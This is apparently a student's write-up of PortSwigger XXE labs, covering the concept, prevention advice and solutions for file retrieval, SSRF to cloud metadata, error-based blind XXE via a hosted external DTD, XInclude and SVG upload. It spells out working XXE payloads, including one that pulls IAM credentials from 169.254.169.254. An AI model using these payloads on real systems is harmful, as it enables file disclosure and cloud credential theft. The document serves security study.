# XML External Entity (XXE) Injection — PortSwigger Web Security Academy

![XML External Entity Injection](images/overview/xxe.png)

﷽

## Concept

XML external entity (XXE) injection occurs when an application parses XML supplied by the user and its parser resolves external entities and DTDs defined in that XML, instead of treating the input as literal text. Because the parser fetches and expands what the attacker declares, this can disclose local files, make the server request internal systems, or exfiltrate data to an attacker-controlled server — visibly, blindly through out-of-band lookups, or blindly through error messages.

- **What it is / detection:** XXE = user-supplied XML parsed with DTD and external entity resolution enabled. Probe with `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>` and check whether the file contents are returned instead of the raw entity reference.
- **External entity file retrieval:** an external general entity (`<!ENTITY xxe SYSTEM "file:///etc/passwd">`) is replaced by the referenced local file's contents when `&xxe;` is used in the document, disclosing files in the response.
- **XXE to SSRF:** the `SYSTEM` identifier does not have to be a local file. Pointing it at an `http://` URL (internal host, cloud metadata endpoint) makes the server itself issue the request, reaching systems that are not directly accessible.
- **Blind XXE (out-of-band):** nothing is reflected back, so the proof is a side effect — the payload forces a DNS/HTTP lookup to an attacker-controlled server (e.g. Burp Collaborator), showing the parser resolved the external entity.
- **XML parameter entity attacks:** parameter entities (`% name;`) operate inside the DTD itself instead of in document content. They redefine other entities and are what make blind exfiltration constructible, since they cannot be used the same way inside the internal DTD subset.
- **Data exfiltration through malicious external DTD:** the payload loads an attacker-hosted external DTD which reads a local file into a parameter entity and embeds it in a `SYSTEM` URL pointing back to the attacker's server, so the file content leaves inside that request.
- **Blind XXE data retrieval through error messages:** file contents are forced into a deliberately failing entity definition (e.g. an entity whose `SYSTEM` path contains the `file` entity). The parser error then echoes the contents — the error message is the exfiltration channel when nothing else is reflected.
- **XInclude file retrieval:** `<?xml version="1.0"?><xi:include parse="text" href="file:///etc/passwd" xmlns:xi="http://www.w3.org/2001/XInclude"/>` includes an external file with no `DOCTYPE` at all, in parsers that support XInclude processing.
- **XXE through image file upload:** SVG images are XML. A malicious SVG uploaded as an image (avatar, thumbnail) is parsed by the server, so `DOCTYPE` entities inside the SVG can read local files or trigger SSRF when the image is processed.
- **Local DTD reuse:** when external DTDs are blocked, an existing DTD already present on the server's filesystem is referenced instead, and one of its parameter entities is redefined locally to turn that trusted local DTD into a file-disclosure, error-based, or out-of-band chain.
- **Prevention:** disable DTD declarations and external entities, parameter entities, and XInclude in the parser configuration (e.g. lxml with `resolve_entities=False` and `no_network=True`, Java parsers with DOCTYPE disallowed or external access protocols empty). Never parse untrusted XML with a resolving parser, and run with least privilege. Input filtering alone is not protection.

---

<details>
<summary>1. External entity file retrieval</summary>

**What I did:**

1. On the product page (**The Giant Enter Key**, `$13.68`), intercepted the **Check stock** request: `POST /product/stock` with `Content-Type: application/xml` and body `<?xml version="1.0" encoding="UTF-8"?><stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>`.
2. Sent it unchanged in Repeater: `200 OK`, `text/plain`, body `644` — the stock count for `productId=1`.
3. Added an external entity to the internal DTD subset and referenced it as the `productId` value: `<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE stockCheck [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>`. The response was `400 Bad Request`: `"Invalid product ID: root:x:0:0:root:/root:/bin/bash ..."` — the full contents of `/etc/passwd` echoed back.

**Why it worked:** the `POST` body is parsed as XML by a server-side parser that processes the internal DTD subset, so the external entity `xxe` is resolved and `&xxe;` is replaced with the contents of `file:///etc/passwd` before the application reads `productId`. The application then rejects that expanded value as an invalid product ID and echoes it in the error, turning the validation message into the file-disclosure channel.

**Screenshots:**

![Burp — baseline stock check XML request intercepted on the product page](images/01-external-entity-file-retrieval/01-baseline-stockcheck-xml-request.png)

![Burp — baseline stockCheck XML returns 644](images/01-external-entity-file-retrieval/02-baseline-stock-response-644.png)

![Burp — XXE replacing productId with file:///etc/passwd returns its contents as invalid product ID](images/01-external-entity-file-retrieval/03-xxe-etc-passwd-invalid-product-id.png)

</details>

---

<details>
<summary>2. XXE to SSRF</summary>

**What I did:**

1. Baseline, same shape as the previous lab: intercepted `POST /product/stock` (`application/xml`, `stockCheck` with `productId=1`, `storeId=1`) and confirmed the normal stock response in Repeater.
2. Control test: kept the Lab 1 payload with `<!ENTITY xxe SYSTEM "file:///etc/passwd">` referenced from `productId` → `400`, `"Invalid product ID: root:x:0:0:root:/root:/bin/bash ..."`. External entities are resolved.
3. Switched only the `SYSTEM` identifier from `file://` to `http://`: `<!ENTITY xxe SYSTEM "http://localhost">` → `400`, `"XML parser exited with error: java.net.ConnectException: Connection refused"`. The server itself attempted the HTTP fetch.
4. Walked the cloud metadata service one path segment at a time, changing only the `SYSTEM` URL (`&xxe;` stays in `productId`): `http://169.254.169.254/` → `Invalid product ID: latest`; `http://169.254.169.254/latest` → `Invalid product ID: meta-data`; `http://169.254.169.254/latest/meta-data` → `Invalid product ID: iam`; `http://169.254.169.254/latest/meta-data/iam` → `Invalid product ID: security-credentials`; `http://169.254.169.254/latest/meta-data/iam/security-credentials` → `Invalid product ID: admin`.
5. Final step: `http://169.254.169.254/latest/meta-data/iam/security-credentials/admin` → `400`, `"Invalid product ID: {"Code":"Success","AccessKeyId":...,"SecretAccessKey":...,"Token":...}"` — the metadata service's credentials JSON returned in the error (values visible in the screenshot).

**Why it worked:** the `SYSTEM` identifier is a generic URI, so moving it from `file:///etc/passwd` to `http://...` turns entity resolution into a server-side request (SSRF) issued by the Java XML parser itself — proven by the `connection refused` fetch to `localhost`. The fetched body is substituted into `&xxe;`/`productId` and echoed in the `Invalid product ID` error, and each metadata response lists the next path segment, so the internal metadata tree is enumerated by following the returned text until the credentials document is reached.

**Screenshots:**

![Burp — baseline stock check XML request on the product page](images/02-xxe-to-ssrf/01-baseline-stockcheck-xml-request.png)

![Burp — control test, file:///etc/passwd entity returns passwd contents](images/02-xxe-to-ssrf/02-control-test-etc-passwd.png)

![Burp — SYSTEM http://localhost returns connection refused from the server parser](images/02-xxe-to-ssrf/03-http-localhost-connection-refused.png)

![Burp — metadata root http://169.254.169.254/ returns latest](images/02-xxe-to-ssrf/04-metadata-ip-returns-latest.png)

![Burp — metadata /latest returns meta-data](images/02-xxe-to-ssrf/05-metadata-latest-returns-meta-data.png)

![Burp — metadata /latest/meta-data returns iam](images/02-xxe-to-ssrf/06-metadata-meta-data-returns-iam.png)

![Burp — metadata /latest/meta-data/iam returns security-credentials](images/02-xxe-to-ssrf/07-metadata-iam-returns-security-credentials.png)

![Burp — metadata iam/security-credentials returns admin](images/02-xxe-to-ssrf/08-metadata-security-credentials-returns-admin.png)

![Burp — metadata iam/security-credentials/admin returns credentials JSON](images/02-xxe-to-ssrf/09-metadata-admin-returns-credentials-json.png)

</details>

---

<details>
<summary>3. Blind XXE through out-of-band interaction</summary>

Status: Todo (not done yet).

Screenshots: none yet.

</details>

---

<details>
<summary>4. XML parameter entity attacks</summary>

Status: Todo (not done yet).

Screenshots: none yet.

</details>

---

<details>
<summary>5. Data exfiltration through malicious external DTD</summary>

Status: Todo (not done yet).

Screenshots: none yet.

</details>

---

<details>
<summary>6. Blind XXE data retrieval through error messages</summary>

**What I did:**

1. Hosted an external DTD on the exploit server (**Craft a response** at the lab's exploit-server URL) containing: `<!ENTITY % file SYSTEM "file:///etc/passwd">`, `<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'file:///invalid/%file;'>">`, `%eval;`, `%exfil;`.
2. Baseline: intercepted the stock check on the product page — `POST /product/stock` (`application/xml`, `stockCheck` with `productId=1`, `storeId=1`) returning the normal stock count.
3. Sent the trigger payload referencing the hosted DTD: `<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "https://exploit-0aa900b603b1755580e49d06014d0070.exploit-server.net/exploit"> %xxe;]><stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>`.
4. The response was `400 Bad Request`: `"XML parser exited with error: java.io.FileNotFoundException: /invalid/root:x:0:0:root:/root:/bin/bash ..."` — the full contents of `/etc/passwd` embedded in the fake path inside the parser error.

**Why it worked:** nothing in the document reflects the file back, so the data is smuggled out through the error channel. The trigger document only loads the attacker-hosted external DTD (`%xxe;`); inside that external DTD, parameter entities may be redefined (`%eval;`), which builds `%exfil` whose `SYSTEM` path is `file:///invalid/%file;` — `&#x25;` is a literal `%`, so the new entity is created during DTD processing instead of being read as an existing reference. When `%exfil;` is expanded, `%file;` (the `/etc/passwd` contents) is substituted into the path, the open of `/invalid/root:x:0:0:...` fails, and the `FileNotFoundException` message echoes the whole path — file contents included — back to the attacker.

**Screenshots:**

![Exploit server — hosted external DTD with %file, %eval and %exfil entities](images/06-blind-xxe-error-messages/01-exploit-server-hosted-external-dtd.png)

![Burp — baseline stock check XML request on the product page](images/06-blind-xxe-error-messages/02-baseline-stockcheck-xml-request.png)

![Burp — external DTD trigger, parser error leaks /etc/passwd inside the invalid path](images/06-blind-xxe-error-messages/03-error-message-leaks-etc-passwd.png)

</details>

---

<details>
<summary>7. XInclude file retrieval</summary>

**What I did:**

1. Baseline: on the product page (**Grow Your Own Spy Kit**, `$10.50`), the stock check is a form submission — `POST /product/stock` with `Content-Type: application/x-www-form-urlencoded` and body `productId=1&storeId=1`, no XML and no `DOCTYPE`.
2. Re-sent it unchanged in Repeater: `200 OK`, body `502` (`Done 109 bytes`) — the normal stock count.
3. Replaced only the `productId` value with an XInclude element, keeping the same form encoding: `productId=<xi:include parse="text" href="file:///etc/passwd" xmlns:xi="http://www.w3.org/2001/XInclude" />&storeId=1` (`Content-Length: 117`) → `400 Bad Request`: `"Invalid product ID: root:x:0:0:root:/root:/bin/bash ..."` — the full contents of `/etc/passwd` returned.

**Why it worked:** the value fed to the XML parser is processed with XInclude enabled, so `<xi:include parse="text" href="file:///etc/passwd"/>` splices the external file's text directly into the document at that position — no `DOCTYPE` and no external entity declaration are needed. That expanded file content becomes the `productId` value, which the application then echoes in the `Invalid product ID` error, exactly as in the entity-based retrieval but reached through XInclude instead of a DTD.

**Screenshots:**

![Burp — baseline stock check as form parameters on the product page](images/07-xinclude-file-retrieval/01-baseline-product-stock-form-request.png)

![Burp — baseline productId/storeId form request returns 502](images/07-xinclude-file-retrieval/02-baseline-stock-response-502.png)

![Burp — XInclude in productId returns /etc/passwd contents as invalid product ID](images/07-xinclude-file-retrieval/03-xinclude-etc-passwd-invalid-product-id.png)

</details>

---

<details>
<summary>8. XXE through image file upload</summary>

**What I did:**

1. Crafted a malicious SVG (`exploit.svg`) locally: `<?xml version="1.0" standalone="yes"?><!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1"><text font-size="16" x="0" y="16">&xxe;</text></svg>`.
2. Uploaded it as the **Avatar** on the blog comment form (`POST /post/comment`, `multipart/form-data`, file part `avatar` with `filename="exploit.svg"`, `Content-Type: image/svg+xml`; name `Peter`, comment `Hello`) → submission accepted, `Thank you for your comment!`.
3. Opened the posted comment's avatar (right-click → **Open Image in New Tab**, and the multipart request in Repeater): instead of an image, the server hostname was rendered as the SVG `<text>` content — `&xxe;` had been replaced by the contents of `/etc/hostname`.
4. Repeated the upload with only the entity target swapped to `file:///etc/passwd`: the avatar then rendered the passwd contents (`root:x:0:0:root:/...`) as image text.
5. Re-fetched the stored avatars directly in Repeater (`GET /post/comment/avatars?filename=1.png`): the responses return the expanded entity text from the stored SVG.

**Why it worked:** SVG is XML, so an uploaded "image" is not inert bytes — when the server stores/serves the avatar it parses the SVG as XML, and that parser resolves the internal DTD subset's external entity. The file contents are substituted into the `<text>&xxe;</text>` element and rendered as the image's visible text, turning a routine avatar upload into an XXE carrier that discloses local files through the image itself.

**Screenshots:**

![Terminal — exploit.svg payload targeting file:///etc/hostname](images/08-xxe-image-file-upload/01-exploit-svg-etc-hostname-payload.png)

![Burp — blog comment form uploading exploit.svg as the avatar](images/08-xxe-image-file-upload/02-blog-comment-upload-exploit-svg-avatar.png)

![Blog — comment submitted confirmation](images/08-xxe-image-file-upload/03-comment-submitted-thank-you.png)

![Burp — multipart avatar request with the hostname SVG in Repeater](images/08-xxe-image-file-upload/04-repeater-avatar-svg-hostname-request.png)

![Browser — avatar image renders the server hostname as text](images/08-xxe-image-file-upload/05-avatar-image-renders-hostname.png)

![Burp — multipart avatar request with the /etc/passwd SVG in Repeater](images/08-xxe-image-file-upload/06-repeater-avatar-svg-etc-passwd-request.png)

![Browser — avatar image renders /etc/passwd contents as text](images/08-xxe-image-file-upload/07-avatar-image-renders-etc-passwd.png)

![Burp — GET stored avatar returns the expanded hostname](images/08-xxe-image-file-upload/08-repeater-get-avatar-hostname-expansion.png)

![Burp — GET stored avatar returns expanded entity contents](images/08-xxe-image-file-upload/09-repeater-get-avatar-expanded-entity.png)

</details>

---

<details>
<summary>9. Local DTD reuse</summary>

Status: Todo (not done yet).

Screenshots: none yet.

</details>
